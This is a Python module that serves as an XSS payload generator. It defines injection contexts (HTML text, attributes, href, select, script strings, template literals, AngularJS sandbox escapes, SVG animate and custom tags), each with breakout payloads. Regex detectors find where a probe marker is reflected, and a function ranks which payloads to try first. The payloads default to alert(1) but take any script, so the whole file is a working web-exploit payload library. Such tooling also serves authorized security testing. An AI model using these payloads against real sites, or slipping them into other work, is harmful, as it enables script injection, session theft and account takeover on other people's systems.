from __future__ import annotations

import re
from dataclasses import dataclass, field
from typing import Callable

MARKER = "xSsPr0be9"
ALERT = "alert(1)"


@dataclass
class Context:
    name: str
    breakouts: list[str]
    detect: Callable[[str], bool] = field(default=lambda dom: False)

    def payloads(self, js: str = ALERT) -> list[str]:
        return [b.format(marker=MARKER, js=js) for b in self.breakouts]


def _in_text(dom: str) -> bool:
    return bool(re.search(r'>[^<>]*' + MARKER, dom))


def _in_attr(dom: str) -> bool:
    return bool(re.search(r'=["\'][^"\'<>]*' + MARKER, dom))


def _in_href(dom: str) -> bool:
    return bool(re.search(r'href\s*=\s*["\'][^"\'<>]*' + MARKER, dom))


def _in_select(dom: str) -> bool:
    return bool(re.search(r'(?is)<select\b[^>]*>(?:(?!</select>).)*' + MARKER, dom))


def _in_script(dom: str) -> bool:
    return bool(re.search(r'(?is)<script\b[^>]*>(?:(?!</script>).)*' + MARKER, dom))


def _in_template(dom: str) -> bool:
    return bool(re.search(r'`[^`]*' + MARKER, dom))


def _ng_app(dom: str) -> bool:
    return "ng-app" in dom


HTML_TEXT = Context(
    "html-text",
    ["<img src=1 onerror={js}>", "<svg onload={js}>", "<script>{js}</script>"],
    _in_text,
)
CSP = Context(
    "csp",
    ["<script>{js}</script>"],
    _in_text,
)
ATTRIBUTE = Context(
    "attribute",
    ['"><img src=1 onerror={js}>', '"><svg onload={js}>', '"><script>{js}</script>',
     "'><img src=1 onerror={js}>", "'><svg onload={js}>", "'><script>{js}</script>"],
    _in_attr,
)
ATTRIBUTE_EVENT = Context(
    "attribute-event",
    ['" autofocus onfocus="{js}', "' autofocus onfocus='{js}"],
    _in_attr,
)
ACCESSKEY = Context(
    "accesskey",
    ["'accesskey='x'onclick='{js}", '"accesskey="x"onclick="{js}'],
    _in_attr,
)
ONCLICK = Context(
    "onclick",
    ["https://x?&apos;-{js}-&apos;", "https://x?&apos;;{js}//"],
)
TEMPLATE_LITERAL = Context(
    "template-literal",
    ["${{{js}}}"],
    _in_template,
)
JS_URL = Context(
    "js-url",
    ["'}},x=x=>{{throw/**/onerror=alert,1337}},toString=x,window+'',{{x:'"],
)
HREF = Context(
    "href",
    ["javascript:{js}"],
    _in_href,
)
SELECT = Context(
    "select",
    ['"></select><img src=1 onerror={js}>', '"></select><svg onload={js}>', '"></select><script>{js}</script>',
     "'></select><img src=1 onerror={js}>", "'></select><svg onload={js}>", "'></select><script>{js}</script>"],
    _in_select,
)
SCRIPT_STRING = Context(
    "script-string",
    ["</script><img src=1 onerror={js}>", "</script><svg onload={js}>", "</script><script>{js}</script>",
     "';{js}//", "\";{js}//", "'-{js}-'", "\\'-{js}//", "\\';{js}//"],
    _in_script,
)
ANGULAR = Context(
    "angular",
    ["{{{{$on.constructor('{js}')()}}}}", "{{{{constructor.constructor('{js}')()}}}}"],
    _ng_app,
)
EVAL = Context(
    "eval",
    ['\\"-{js}}}//', '"-{js}}}//', "'-{js}}}//"],
)
STORED = Context(
    "stored",
    ["<><img src=1 onerror={js}>", "<><svg onload={js}>", "<><script>{js}</script>"],
)
SVG_ONBEGIN = Context(
    "svg-onbegin",
    ["<svg><animatetransform onbegin={js}>"],
)
SVG_ANIMATE = Context(
    "svg-animate",
    ["<svg><a><animate attributeName=href values=javascript:{js} /><text x=20 y=20>Click me</text></a></svg>"],
)
CUSTOM_TAG = Context(
    "custom-tag",
    ["<xss id=x onfocus={js} tabindex=1>"],
)

CANDIDATES = [HTML_TEXT, CSP, HREF, ATTRIBUTE, ATTRIBUTE_EVENT, ACCESSKEY, SELECT,
              TEMPLATE_LITERAL, JS_URL, SCRIPT_STRING, ANGULAR, EVAL, STORED, SVG_ONBEGIN,
              SVG_ANIMATE, CUSTOM_TAG]


def ranked(dom: str) -> list[Context]:
    hit = [c for c in CANDIDATES if c.detect(dom)]
    rest = [c for c in CANDIDATES if c not in hit]
    return hit + rest
